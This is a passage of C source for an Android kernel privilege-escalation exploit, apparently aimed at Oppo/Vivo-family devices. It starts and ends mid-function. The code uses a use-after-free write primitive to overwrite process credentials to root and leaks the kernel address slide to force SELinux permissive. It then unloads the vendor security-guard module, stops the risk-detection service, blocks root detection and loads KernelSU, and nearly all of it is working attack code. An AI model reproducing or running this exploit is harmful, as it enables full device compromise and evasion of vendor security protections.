    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0)
        return 0;
    b[n] = 0;
    p = strstr(b, "GT=");
    if (!p)
        return 0;
    p += 3;
    while (nt < max) {
        char *end;

        while (*p == ' ' || *p == '\t')
            p++;
        if (!*p || *p == '\n')
            break;
        t[nt] = strtoull(p, &end, 16);
        if (end == p)
            break;
        nt++;
        p = end;
        if (*p == ',')
            p++;
        else
            break;
    }
    return nt;
}

static void dump_agent_res(void)
{
    static char b[8192];
    int fd = open(agent_res_path(), O_RDONLY);
    ssize_t n;
    char *line, *save = NULL;

    if (fd < 0)
        return;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0)
        return;
    b[n] = 0;
    for (line = strtok_r(b, "\n", &save); line; line = strtok_r(NULL, "\n", &save)) {
        if (!strncmp(line, "GS", 2) || !strncmp(line, "GATE", 4) ||
            !strncmp(line, "GT", 2) || !strncmp(line, "MISS", 4) ||
            !strncmp(line, "LOADKSU", 7))
            UHIDROOT_LOG("[a] %s\n", line);
    }
}

static void truncate_res(void)
{
    int fd = open(agent_res_path(), O_WRONLY | O_TRUNC);

    if (fd >= 0)
        close(fd);
}

static void dump_tail(const char *tag)
{
    static char b[8192];
    int fd = open(agent_res_path(), O_RDONLY);
    ssize_t n;
    off_t end;

    if (fd < 0) { UHIDROOT_LOG("[a] %s: res unavailable\n", tag); return; }
    end = lseek(fd, 0, SEEK_END);
    if (end > 7000) lseek(fd, end - 7000, SEEK_SET);
    else lseek(fd, 0, SEEK_SET);
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0) { UHIDROOT_LOG("[a] %s: empty\n", tag); return; }
    b[n] = 0;
    UHIDROOT_LOG("[a] %s tail:\n%s\n", tag, b);
}

static void dump_file_all(const char *path, const char *tag)
{
    static char b[4096];
    int fd = open(path, O_RDONLY);
    ssize_t n;
    off_t end;

    if (fd < 0) { UHIDROOT_LOG("[a] %s: unavailable\n", tag); return; }
    end = lseek(fd, 0, SEEK_END);
    if (end > 3800) lseek(fd, end - 3800, SEEK_SET);
    else lseek(fd, 0, SEEK_SET);
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0) { UHIDROOT_LOG("[a] %s: empty\n", tag); return; }
    b[n] = 0;
    UHIDROOT_LOG("[a] %s:\n%s\n", tag, b);
}

static char agent_state(void)
{
    char path[64], buf[512];
    int fd, pid = 0;
    char state = '?';
    ssize_t n;

    snprintf(path, sizeof(path), "/proc/%d/stat", (int)g_child_pid);
    fd = open(path, O_RDONLY);
    if (fd < 0) return 'X';
    n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0) return 'X';
    buf[n] = 0;
    {
        char *p = strrchr(buf, ')');
        if (p && p[1] == ' ') state = p[2];
    }
    (void)pid;
    return state;
}

/* Yuehong workbench safety settings (PYB110_YH_*, injected by the runner).
 * The plant runs as shell; the root commands are executed by the uid-0 agent
 * through its "run" executor, in the permissive pre-loadksu window. Every mode
 * runs the SAME canonical script (PYB110_YH_SAFETY, staged by the runner):
 * safe mode marks per-module /data/adb/modules/<id>/disable (never the global
 * /data/adb/ksu/disable), off is a no-op; guard/riskdetect are verified by the
 * script itself. The agent does not inherit the plant's environment, so the
 * wrapper embeds the script path and exports YH_SAFETY_RES explicitly.
 * Best-effort: never changes the exploit verdict. */
static void yh_pre_ksu_safety(void) {
    const char *sf = getenv("PYB110_YH_SAFE_FLAG");
    const char *rg = getenv("PYB110_YH_RMMOD_GUARD");
    const char *sr = getenv("PYB110_YH_STOP_RISKDETECT");
    const char *yp = getenv("PYB110_YH_SAFETY");
    char script[2048];
    int fd;

    if (!sf && !rg && !sr)
        return;
    if (!yp || !yp[0]) {
        printf("[设置] 安全设置脚本缺失（跳过，不影响提权结果）\n");
        fflush(stdout);
        return;
    }
    snprintf(script, sizeof(script),
             "#!/system/bin/sh\n"
             "export YH_SAFETY_RES=/data/local/tmp/yh_safety.res\n"
             "if [ -f '%s' ]; then\n"
             "  exec sh '%s' %s %s %s\n"
             "else\n"
             "  echo '[设置] 安全设置脚本缺失（跳过，不影响提权结果）'\n"
             "  echo flag:1 >> \"$YH_SAFETY_RES\"\n"
             "  echo guard:1 >> \"$YH_SAFETY_RES\"\n"
             "  echo risk:1 >> \"$YH_SAFETY_RES\"\n"
             "  echo done >> \"$YH_SAFETY_RES\"\n"
             "fi\n",
             yp, yp,
             (sf && sf[0] == '1') ? "1" : "0",
             (sr && sr[0] == '1') ? "1" : "0",
             (rg && rg[0] == '1') ? "1" : "0");

    unlink("/data/local/tmp/yh_safety.res");
    fd = open("/data/local/tmp/yh_safety.res", O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (fd >= 0)
        close(fd);
    fd = open("/data/local/tmp/yh_safety.sh", O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (fd < 0)
        return;
    if (write(fd, script, strlen(script)) < 0) {
        close(fd);
        return;
    }
    close(fd);
    fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
    if (fd >= 0) {
        const char *c = "run /system/bin/sh /data/local/tmp/yh_safety.sh\n";

        if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
        close(fd);
    }
    for (int i = 0; i < 60; i++) {
        if (file_contains("/data/local/tmp/yh_safety.res", "done"))
            break;
        usleep(100000);
    }
    {
        char rb[512];
        int rfd = open("/data/local/tmp/yh_safety.res", O_RDONLY);
        ssize_t rn = rfd >= 0 ? read(rfd, rb, sizeof(rb) - 1) : -1;

        if (rfd >= 0)
            close(rfd);
        if (rn > 0) {
            rb[rn] = 0;
            if (sf && sf[0] == '1') {
                int ok = strstr(rb, "flag:0") != NULL;
                printf("[设置] 安全模式%s（native root，KernelSU 激活前）\n",
                       ok ? "：模块禁用旗标已写入（重启后生效）" : "旗标写入失败（不影响提权结果）");
            }
            if (rg && rg[0] == '1')
                printf("[设置] 卸载内核安全防护 %s（native root，KernelSU 激活前）\n",
                       strstr(rb, "guard:0") ? "完成" : "失败（不影响提权结果）");
            if (sr && sr[0] == '1')
                printf("[设置] 停用安全警告 %s（native root，KernelSU 激活前）\n",
                       strstr(rb, "risk:0") ? "完成" : "失败（不影响提权结果）");
            fflush(stdout);
        }
    }
}

static __attribute__((used, noinline)) int run_ksu_stage(void)
{
    unsigned long long targets[8];
    int nt = 0, zeroed = 0;
    char cmd[128];

    if (!g_stage_slide) {
        UHIDROOT_LOG("[-] no slide\n");
        return -1;
    }
    UHIDROOT_LOG("[k] agent_alive=%d state=%c\n",
           g_child_pid > 0 && kill(g_child_pid, 0) == 0, agent_state());
    {
        int wst = 0;
        pid_t wr = waitpid(g_child_pid, &wst, WNOHANG);
        UHIDROOT_LOG("[k] agent_wait=%d st=%#x sig=%d\n", (int)wr, wst,
               WIFSIGNALED(wst) ? WTERMSIG(wst) : 0);
    }
    dump_file_all(agent_exit_path(), "agent.exit");
    dump_file_all(agent_hb_path(), "agent.hb");
    agent_cmd("id\n");
    usleep(300000);
    dump_tail("id");
    snprintf(cmd, sizeof(cmd), "gatescan %#llx\n", g_stage_slide);
    agent_cmd(cmd);
    for (int i = 0; i < 120 && nt == 0; i++) {
        nt = read_gt(targets, 8);
        if (nt == 0)
            usleep(100000);
    }
    UHIDROOT_LOG("[k] gate targets=%d\n", nt);
    dump_agent_res();
    dump_tail("gatescan");
    for (int i = 0; i < nt; i++) {
        if (uaf_write_once(targets[i], 160, 1) == 0)
            zeroed++;
        UHIDROOT_LOG("[k] zero[%d]=%#llx fired\n", i, targets[i]);
    }
    UHIDROOT_LOG("[k] zeroed=%d/%d\n", zeroed, nt);
    if (nt > 0) {
        char pcmd[320];
        int off = snprintf(pcmd, sizeof(pcmd), "peek");

        for (int i = 0; i < nt && off < (int)sizeof(pcmd) - 32; i++)
            off += snprintf(pcmd + off, sizeof(pcmd) - (size_t)off,
                            " %#llx", targets[i]);
        snprintf(pcmd + off, sizeof(pcmd) - (size_t)off, "\n");
        agent_cmd(pcmd);
        usleep(300000);
        dump_tail("peek");
    }
    if (nt == 0)
        return -1;
    if (ensure_assets() != 0) {
        UHIDROOT_LOG("[-] assets failed\n");
        return -1;
    }
    yh_pre_ksu_safety();
    snprintf(cmd, sizeof(cmd), "loadksu %#llx allow_shell=1\n", g_stage_slide);
    agent_cmd(cmd);
    for (int i = 0; i < 600; i++) {
        if (modules_live("kernelsu"))
            break;
        usleep(100000);
    }
    demo:
    dump_tail("loadksu");
    UHIDROOT_LOG("[k] module_live=%d\n", modules_live("kernelsu"));
    if (modules_live("kernelsu") && g_ksud[0]) {
        char script[2048];

        /* KSU injection drops some vendor allows; keep the audio, camera,
           sensor-factory and power/health HALs out of enforcing until the
           policy is repaired.  The sensorfactory gap breaks raise-to-wake;
           the other two are the same class of dropped allow. */
        snprintf(script, sizeof(script),
                 "printf \"%s sepolicy patch 'permissive hal_audio_default'\\n"
                 "%s sepolicy patch 'permissive hal_camera_default'\\n"
                 "%s sepolicy patch 'permissive vivocameraserver'\\n"
                 "%s sepolicy patch 'permissive hal_sensorfactory_default'\\n"
                 "%s sepolicy patch 'permissive vendor_hal_poweroptservice_qti'\\n"
                 "%s sepolicy patch 'permissive vendor_shsusrd'\\n\" | '%s' debug su",
                 g_ksud, g_ksud, g_ksud, g_ksud, g_ksud, g_ksud, g_ksud);
        run_tool("/system/bin/sh", "-c", script);
        UHIDROOT_LOG("[k] hal sepolicy done\n");
    }
    return modules_live("kernelsu") ? 0 : -1;
}


static int chain_fast(int pid, unsigned long long cred) {
    unsigned lo = 0, hi = 0;
    unsigned long long slide, st;
    long t0 = now_ms();
    int fd;

    run_tool("/system/bin/sh", "-c",
             "am force-stop com.oplus.exsystemservice; "
             "am force-stop com.oplus.securitypermission");
    patch_agent(pid, cred, 0, 1);
    if (leak_word(2288, &lo) < 0)
        return -1;
    usleep(600000);
    if (leak_word(2289, &hi) < 0)
        return -1;
    slide = (((unsigned long long)hi << 32) | lo) - LINK_ADD_WORKER;
    st = LINK_SELINUX_STATE + slide;
    UHIDROOT_LOG("[f] slide=%#llx st=%#llx\n", slide, st);
    if (try_permissive(st) < 0) {
        UHIDROOT_LOG("[f] permissive failed\n");
        return -1;
    }
    {
        char v = 0;

        for (int i = 0; i < 6; i++) {
            file_first_char("/sys/fs/selinux/mls", &v);
            if (v == '1')
                break;
            uaf_write_once(st + 1, 1024, 0);
        }
        file_first_char("/sys/fs/selinux/mls", &v);
        UHIDROOT_LOG("[f] permissive=%ldms mls=%c\n", now_ms() - t0, v ? v : '?');
    }
    run_tool("/system/bin/sh", "-c",
             "am force-stop com.oplus.securitypermission; "
             "am force-stop com.oplus.exsystemservice");
    fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
    if (fd >= 0) {
        const char *c = "unloadguard\n";

        if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
        close(fd);
    }
    for (int i = 0; i < 40 && modules_have("oplus_secure_guard_new"); i++)
        usleep(50000);
    UHIDROOT_LOG("[f] guard_left2=%d %ldms\n",
           modules_have("oplus_secure_guard_new"), now_ms() - t0);
    fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
    if (fd >= 0) {
        const char *c = "reloadpolicy\n";

        if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
        close(fd);
    }
    for (int i = 0; i < 400; i++) {
        if (file_contains("/data/local/tmp/agent.res", "RELOADPOLICY wr=2315154"))
            break;
        usleep(100000);
    }
    UHIDROOT_LOG("[f] reloadpolicy=%d %ldms\n",
           file_contains("/data/local/tmp/agent.res", "RELOADPOLICY wr=2315154"),
           now_ms() - t0);
    yh_pre_ksu_safety();
    fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
    if (fd >= 0) {
        char c[64];
        int n = snprintf(c, sizeof(c), "loadksu %#llx allow_shell=1\n", slide);

        if (write(fd, c, (size_t)n) < 0) { /* ignore */ }
        close(fd);
    }
    for (int i = 0; i < 100; i++) {
        if (modules_live("kernelsu"))
            break;
        if (kill(pid, 0) != 0)
            break;
        usleep(100000);
    }
    {
        char v = 0;

        file_first_char("/sys/fs/selinux/enforce", &v);
        UHIDROOT_LOG("[f] module_live=%d enforce=%c total=%ldms\n",
               modules_live("kernelsu"), v ? v : '?', now_ms() - t0);
    }
    if (modules_live("kernelsu")) {
        char out[2048], ksud[512], script[2048];

        if (run_capture((char *[]){ (char *)"/system/bin/pm", (char *)"path",
                                    (char *)"me.weishu.kernelsu", NULL },
                        out, sizeof(out)) == 0 && strstr(out, "package:")) {
            char *pth = strstr(out, "package:") + 8;
            char *nl = strchr(pth, '\n');

            if (nl)
                *nl = 0;
            snprintf(ksud, sizeof(ksud), "%s", pth);
            {
                char *sfx = strstr(ksud, "/base.apk");

                if (sfx)
                    snprintf(sfx, sizeof(ksud) - (size_t)(sfx - ksud),
                             "/lib/arm64/libksud.so");
            }
        } else {
            return modules_live("kernelsu") ? 0 : -1;
        }
        snprintf(script, sizeof(script),
                 "printf \"%s sepolicy patch 'permissive hal_audio_default'\\n"
                 "%s sepolicy patch 'permissive hal_camera_default'\\n"
                 "%s sepolicy patch 'permissive vivocameraserver'\\n"
                 "%s sepolicy patch 'permissive hal_sensorfactory_default'\\n"
                 "%s sepolicy patch 'permissive vendor_hal_poweroptservice_qti'\\n"
                 "%s sepolicy patch 'permissive vendor_shsusrd'\\n\" | '%s' debug su",
                 ksud, ksud, ksud, ksud, ksud, ksud, ksud);
        run_tool("/system/bin/sh", "-c", script);
        {
            int wf = open("/data/local/tmp/post.sh", O_WRONLY | O_CREAT | O_TRUNC, 0755);

            if (wf >= 0) {
                const char *sh =
                    "setprop persist.sys.oost.system_root_detection_blocked 1\n"
                    "service list | grep color_screenshot\n";

                if (write(wf, sh, strlen(sh)) < 0) { /* ignore */ }
                close(wf);
            }
        }
        snprintf(script, sizeof(script),
                 "printf 'sh /data/local/tmp/post.sh\\n' | '%s' debug su 2>&1 | tail -8",
                 ksud);
        run_tool("/system/bin/sh", "-c", script);
        UHIDROOT_LOG("[f] root_post done %ldms guard_left=%d\n",
               now_ms() - t0, modules_have("oplus_secure_guard_new"));
    }
    return modules_live("kernelsu") ? 0 : -1;
}

static int chain_all(int pid, unsigned long long cred) {
    unsigned lo = 0, hi = 0;
    unsigned long long slide, st;
    long t0 = now_ms();
    int fd;

    patch_agent(pid, cred, 1, 1);
    {
        fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
        if (fd >= 0) {
            const char *c = "unloadguard\n";

            if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
            close(fd);
        }
        for (int i = 0; i < 30; i++) {
            if (file_contains("/data/local/tmp/agent.res",
                              "UNLOADGUARD oplus_secure_guard_new rc="))
                break;
            usleep(100000);
        }
        {
            char rb[4096];
            int rfd = open(agent_res_path(), O_RDONLY);
            ssize_t rn = rfd >= 0 ? read(rfd, rb, sizeof(rb) - 1) : -1;

            if (rfd >= 0)
                close(rfd);
            if (rn > 0) {
                char *p2;

                rb[rn] = 0;
                p2 = strstr(rb, "UNLOADGUARD oplus_secure_guard_new");
                if (p2) {
                    char *nl = strchr(p2, '\n');

                    if (nl)
                        *nl = 0;
                    UHIDROOT_LOG("[a] %s\n", p2);
                } else {
                    UHIDROOT_LOG("[a] unloadguard: no marker\n");
                }
            }
        }
    }
    if (leak_word(2288, &lo) < 0)
        return -1;
    usleep(600000);
    if (leak_word(2289, &hi) < 0)
        return -1;
    slide = (((unsigned long long)hi << 32) | lo) - LINK_ADD_WORKER;
    st = LINK_SELINUX_STATE + slide;
    UHIDROOT_LOG("[a] slide=%#llx selinux_state=%#llx\n", slide, st);
    if (try_permissive(st) < 0) {
        UHIDROOT_LOG("[a] permissive failed\n");
        return -1;
    }
    UHIDROOT_LOG("[a] permissive ok %ldms\n", now_ms() - t0);
    if (try_initialized(st) < 0) {
        UHIDROOT_LOG("[a] initialized failed\n");
        return -1;
    }
    UHIDROOT_LOG("[a] initialized ok %ldms\n", now_ms() - t0);
    if (exec_test)
        patch_full_caps(pid, cred);
    fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
    if (fd >= 0) {
        const char *c = "stoprisk\n";

        if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
        close(fd);
    }
    {
        int ok = 0;
        char zbuf[256];

        for (int i = 0; i < 50; i++) {
            char *argv[] = { (char *)"/system/bin/getprop",
                             (char *)"init.svc.riskdetect", NULL };

            run_capture(argv, zbuf, sizeof(zbuf));
            if (strstr(zbuf, "stopped")) {
                ok = 1;
                break;
            }
            usleep(100000);
        }
        UHIDROOT_LOG("[a] stoprisk=%d %ldms\n", ok, now_ms() - t0);
    }
    if (exec_test) {
        fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
        if (fd >= 0) {
            const char *c = "run /data/local/tmp/capdump\n";

            if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
            close(fd);
        }
        for (int i = 0; i < 50; i++) {
            if (file_contains("/data/local/tmp/agent.res", "capget rc="))
                break;
            usleep(100000);
        }
        {
            char rb[8192];
            int rfd = open(agent_res_path(), O_RDONLY);
            ssize_t rn = rfd >= 0 ? read(rfd, rb, sizeof(rb) - 1) : -1;

            if (rfd >= 0)
                close(rfd);
            if (rn > 0) {
                char *p2;

                rb[rn] = 0;
                p2 = strstr(rb, "capget rc=");
                if (p2) {
                    char *nl = strchr(p2, '\n');

                    if (nl)
                        *nl = 0;
                    UHIDROOT_LOG("[x] %s\n", p2);
                }
            }
        }
    }
    fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
    if (fd >= 0) {
        const char *c = "reloadpolicy\n";

        if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
        close(fd);
    }
    for (int i = 0; i < 450; i++) {
        if (file_contains("/data/local/tmp/agent.res", "RELOADPOLICY wr="))
            break;
        usleep(100000);
    }
    UHIDROOT_LOG("[a] reloadpolicy=%d %ldms\n",
           file_contains("/data/local/tmp/agent.res", "RELOADPOLICY wr="),
           now_ms() - t0);
    {
        int pf = open("/data/local/tmp/policy.bin", O_WRONLY | O_CREAT | O_TRUNC, 0666);

        if (pf >= 0)
            close(pf);
        chmod("/data/local/tmp/policy.bin", 0666);
        fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
        if (fd >= 0) {
            const char *c = "dumppolicy /data/local/tmp/policy.bin\n";

            if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
            close(fd);
        }
        for (int i = 0; i < 50; i++) {
            if (file_contains("/data/local/tmp/agent.res", "DUMPPOLICY wr="))
                break;
            usleep(100000);
        }
        UHIDROOT_LOG("[f] dumppolicy=%d %ldms\n",
               file_contains("/data/local/tmp/agent.res", "DUMPPOLICY wr="),
               now_ms() - t0);
    }
    fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
    if (fd >= 0) {
        const char *c = "reloadpolicy\n";

        if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
        close(fd);
    }
    for (int i = 0; i < 400; i++) {
        if (file_contains("/data/local/tmp/agent.res", "RELOADPOLICY wr=2315154"))
            break;
        usleep(100000);
    }
    UHIDROOT_LOG("[f] reloadpolicy=%d %ldms\n",
           file_contains("/data/local/tmp/agent.res", "RELOADPOLICY wr=2315154"),
           now_ms() - t0);
    yh_pre_ksu_safety();
    fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
    if (fd >= 0) {
        char c[64];
        int n = snprintf(c, sizeof(c), "loadksu %#llx allow_shell=1\n", slide);

        if (write(fd, c, (size_t)n) < 0) { /* ignore */ }
        close(fd);
    }
    for (int i = 0; i < 120; i++) {
        char v = 0;

        if (file_first_char("/sys/fs/selinux/enforce", &v) == 0 && v == '1' &&
            modules_live("kernelsu"))
            break;
        if (kill(pid, 0) != 0)
            break;
        usleep(100000);
    }
    {
        char v = 0;

        file_first_char("/sys/fs/selinux/enforce", &v);
        UHIDROOT_LOG("[a] module_live=%d enforce=%c total=%ldms\n",
               modules_live("kernelsu"), v ? v : '?', now_ms() - t0);
    }
    return modules_live("kernelsu") ? 0 : -1;
}

static int read_status_fields(int pid, int *euid, int *fsuid,
                              unsigned long long *capeff, int *uid0) {
    char path[64], buf[4096];
    int fd;
    ssize_t n;
    char *line;

    snprintf(path, sizeof(path), "/proc/%d/status", pid);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = 0;
    for (line = strtok(buf, "\n"); line; line = strtok(NULL, "\n")) {
        unsigned a, b, c, d;

        if (sscanf(line, "Uid: %u %u %u %u", &a, &b, &c, &d) == 4) {
            *uid0 = a == 0;
            *euid = (int)b;
            *fsuid = (int)d;
        } else if (!strncmp(line, "CapEff:", 7)) {
            unsigned long long v = 0;

            sscanf(line + 7, "%llx", &v);
            *capeff = v;
        }
    }
    return 0;
}


static void patch_full_caps(int pid, unsigned long long cred) {
    long spray = 1024;

        unsigned long long ti = cred + 0x32, tp = cred + 0x3a,
                           tb = cred + 0x4a, ta = cred + 0x52;
        int li = 0, lp = 0, lb = 0, la = 0;

        for (int r = 0; r < 12 && !(li && lp && lb && la); r++) {
            char b[4096];
            char path[64];
            int fd;
            ssize_t n;
            char *line;

            if (!li)
                uaf_write_once(ti, spray, 0);
            if (!lp)
                uaf_write_once(tp, spray, 0);
            if (!lb)
                uaf_write_once(tb, spray, 0);
            if (!la && lp)
                uaf_write_once(ta, spray, 0);
            snprintf(path, sizeof(path), "/proc/%d/status", pid);
            fd = open(path, O_RDONLY);
            if (fd < 0)
                break;
            n = read(fd, b, sizeof(b) - 1);
            close(fd);
            if (n <= 0)
                break;
            b[n] = 0;
            for (line = strtok(b, "\n"); line; line = strtok(NULL, "\n")) {
                unsigned long long v = 0;

                if (!strncmp(line, "CapInh:", 7) &&
                    sscanf(line + 7, "%llx", &v) == 1)
                    li = v == 0x0e00050000ULL;
                else if (!strncmp(line, "CapPrm:", 7) &&
                         sscanf(line + 7, "%llx", &v) == 1)
                    lp = v == 0x0e00050000ULL;
                else if (!strncmp(line, "CapBnd:", 7) &&
                         sscanf(line + 7, "%llx", &v) == 1)
                    lb = v == 0x0e00050000ULL;
                else if (!strncmp(line, "CapAmb:", 7) &&
                         sscanf(line + 7, "%llx", &v) == 1)
                    la = v == 0x0e00050000ULL;
            }
            UHIDROOT_LOG("[p] caps r%d inh=%d prm=%d bnd=%d amb=%d\n",
                   r, li, lp, lb, la);
        }
}

static void patch_agent(int pid, unsigned long long cred, int want_root,
                        int want_caps) {
    unsigned long long tu = cred + 0x8, te = cred + 0x14, tf = cred + 0x1c,
                       tg = cred + 0x24, tc = cred + 0x42, tb = cred + 0x4a;
    int lu = 0, le = 0, lf = 0, lc = 0;
    long spray = 1024;
    long t_all = now_ms();
    int done;

    for (int r = 0; r < 10; r++) {
        long t0 = now_ms();
        int euid = -1, fsuid = -1;
        unsigned long long cap = 0;

        if (kill(pid, 0) != 0) {
            UHIDROOT_LOG("[p] agent %d is gone, abort\n", pid);
            return;
        }
        if (want_root && !lu)
            uaf_write_once(tu, spray, 1);
        if (want_root && !le)
            uaf_write_once(te, spray, 0);
        if (want_caps && !lf) {
            uaf_write_once(tf, spray, 1);
            uaf_write_once(tg, spray, 1);
        }
        if (want_caps && !lc) {
            uaf_write_once(tc, spray, 0);
            uaf_write_once(tb, spray, 0);
        }
        if (read_status_fields(pid, &euid, &fsuid, &cap, &lu) == 0) {
            le = euid == 0;
            lf = fsuid == 0;
            lc = cap == 0x0e00050000ULL;
        }
        UHIDROOT_LOG("[p] round %d %ldms uid=%d euid=%d fsuid=%d cap=%#llx\n",
               r, now_ms() - t0, lu, euid, fsuid, cap);
        done = (!want_root || (lu && le)) && (!want_caps || (lf && lc));
        if (done)
            break;
        spray = 4096;
    }
    UHIDROOT_LOG("[p] patch total %ldms uid=%d euid=%d fsuid=%d cap=%d\n",
           now_ms() - t_all, lu, le, lf, lc);
}

struct shstate {
    int pid;
    volatile int stop;
    struct scan_res res;
    unsigned long reads, unaligned, rmin, rmax;
};

static void merge_res(struct scan_res *dst, const struct scan_res *src) {
    dst->pid_hits += src->pid_hits;
    dst->cred_any += src->cred_any;
    dst->cache_any += src->cache_any;
    for (int k = 0; k < src->navc && dst->navc < 4; k++)
        dst->avc[dst->navc++] = src->avc[k];
    dst->cred_hits += src->cred_hits;
    dst->blob_hits += src->blob_hits;
    for (int k = 0; k < src->ncreds && dst->ncreds < 8; k++) {
        int dup = 0;

        for (int m = 0; m < dst->ncreds; m++)
            if (dst->creds[m] == src->creds[k])
                dup = 1;
        if (!dup)
            dst->creds[dst->ncreds++] = src->creds[k];
    }
    for (int k = 0; k < src->npairs && dst->npairs < 8; k++) {
        dst->pair_cred[dst->npairs] = src->pair_cred[k];
        dst->pair_blob[dst->npairs] = src->pair_blob[k];
        dst->npairs++;
    }
    for (int k = 0; k < src->nhist && dst->nhist < 16; k++) {
        int dup = 0;

        for (int m = 0; m < dst->nhist; m++)
            if (dst->hist[m].type == src->hist[k].type) {
                dst->hist[m].n += src->hist[k].n;
                dup = 1;
            }
        if (!dup) {
            dst->hist[dst->nhist].type = src->hist[k].type;
            dst->hist[dst->nhist].n = src->hist[k].n;
            dst->nhist++;
        }
    }
}

static void reader_loop(struct shstate *sh) {
    static unsigned char buf[8][65536];
    int fds[NCPU];
    char path[128];

    for (int c = 0; c < NCPU; c++) {
        snprintf(path, sizeof(path), TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", c);
        fds[c] = open(path, O_RDONLY | O_NONBLOCK);
    }
    while (!sh->stop) {
        int got = 0;

        for (int c = 0; c < NCPU; c++) {
            for (int rounds = 0; rounds < 16; rounds++) {
                ssize_t n;

                if (fds[c] < 0)
                    break;
                n = read(fds[c], buf[c], sizeof(buf[c]));
                if (n <= 0)
                    break;
                {
                    struct scan_res r;

                    sh->reads++;
                    if ((size_t)n % 4096)
                        sh->unaligned++;
                    if (sh->rmin == 0 || (size_t)n < sh->rmin)
                        sh->rmin = (size_t)n;
                    if ((size_t)n > sh->rmax)
                        sh->rmax = (size_t)n;
                    scan_ring(buf[c], (size_t)n, sh->pid, &r);
                    merge_res(&sh->res, &r);
                }
                got = 1;
            }
        }
        usleep(500);
    }
    for (int c = 0; c < NCPU; c++)
        if (fds[c] >= 0)
            close(fds[c]);
}

int main(int argc, char **argv) {
    struct scan_res res;

    if (argc > 1 && !strcmp(argv[1], "__agent"))
        return agent_main();
    pid_t child, rd;
    int pfd[2];
    struct shstate *sh;
    int chain_rc = -1;
    int early_perm = 0, pr_early = -1;

    for (int i = 1; i < argc; i++)
        if (!strcmp(argv[i], "-v"))
            verbose = 1;
        else if (!strcmp(argv[i], "run"))
            engine_run = 1;
        else if (!strcmp(argv[i], "-e") && i + 1 < argc)
            exec_path = argv[++i];
        else if (!strcmp(argv[i], "-w") && i + 1 < argc)
            watch_pid = atoi(argv[++i]);
        else if (!strcmp(argv[i], "-c") && i + 1 < argc)
            watch_cmd = argv[++i];
        else if (!strcmp(argv[i], "-p"))
            patch_mode = 1;
        else if (!strcmp(argv[i], "-a"))
            patch_mode = 1, all_mode = 1;
        else if (!strcmp(argv[i], "-x"))
            exec_test = 1;
        else if (!strcmp(argv[i], "-f"))
            fast_mode = 1;
        else if (!strcmp(argv[i], "-s"))
            perm_mode = 1;
        else if (!strcmp(argv[i], "-k"))
            ksu_mode = 1;
    setvbuf(stdout, NULL, _IONBF, 0);
    if (engine_run) {
        fast_mode = 1;
        patch_mode = 1;
        printf("EXPLOIT=WACOM61821\n");
        if (ensure_assets() != 0)
            return 1;
    }
    if (patch_mode) {
        int fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);

        if (fd >= 0)
            close(fd);
        if (all_mode || fast_mode) {
            fd = open(agent_res_path(), O_WRONLY | O_TRUNC);
            if (fd >= 0)
                close(fd);
        }
    }

    /* The patched agent must stay idle only for a short window: bring the
       device permissive before it is spawned, not while it waits alive. */
    early_perm = patch_mode && perm_mode && !engine_run && !all_mode && !watch_pid;
    if (early_perm)
        pr_early = stage_permissive();

    if (trace_prepare() < 0) {
        UHIDROOT_LOG("[-] trace prepare failed (rss_stat trigger)\n");
        return 2;
    }
    UHIDROOT_LOG("[+] kmem events armed\n");

    if (watch_pid) {
        child = watch_pid;
        pfd[0] = pfd[1] = -1;
    } else {
        if (pipe(pfd) != 0) {
            UHIDROOT_PERROR("pipe");
            return 3;
        }
        child = spawn_gated_child(pfd[0]);
        if (child < 0) {
            UHIDROOT_PERROR("fork");
            return 3;
        }
        close(pfd[0]);
    }

    g_child_pid = child;
    sh = mmap(NULL, sizeof(*sh), PROT_READ | PROT_WRITE,
              MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (sh == MAP_FAILED)
        return 4;
    memset(sh, 0, sizeof(*sh));
    sh->pid = (int)child;
    rd = fork();
    if (rd == 0) {
        nice(10);
        reader_loop(sh);
        _exit(0);
    }
    if (rd < 0)
        return 3;

    if (watch_pid) {
        if (watch_cmd) {
            int fd = open(agent_cmd_path(), O_WRONLY | O_TRUNC);

            UHIDROOT_LOG("[*] cmd open=%d", fd);
            if (fd >= 0) {
                ssize_t wn = write(fd, watch_cmd, strlen(watch_cmd));

                UHIDROOT_LOG(" write=%zd errno=%d", wn, errno);
                close(fd);
            }
            UHIDROOT_LOG("\n");
        }
        usleep(1200000);
        if (watch_cmd) {
            char b[64];
            int fd = open(watch_file, O_RDONLY);
            ssize_t n = fd >= 0 ? read(fd, b, sizeof(b) - 1) : -1;

            if (fd >= 0)
                close(fd);
            UHIDROOT_LOG("[*] cmd after: n=%zd\n", n);
        }
    } else {
